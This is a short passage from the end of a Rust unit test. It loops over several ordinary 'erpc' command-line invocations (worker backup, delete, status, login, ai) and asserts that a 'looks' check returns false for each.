            "erpc worker backup now",
            "erpc worker delete bot --release-server",
            "erpc worker status bot other",
            "erpc worker status --dir",
            "erpc login",
            "erpc ai -m hello",
        ] {
            assert!(!looks(command), "{command}");
        }
    }
}
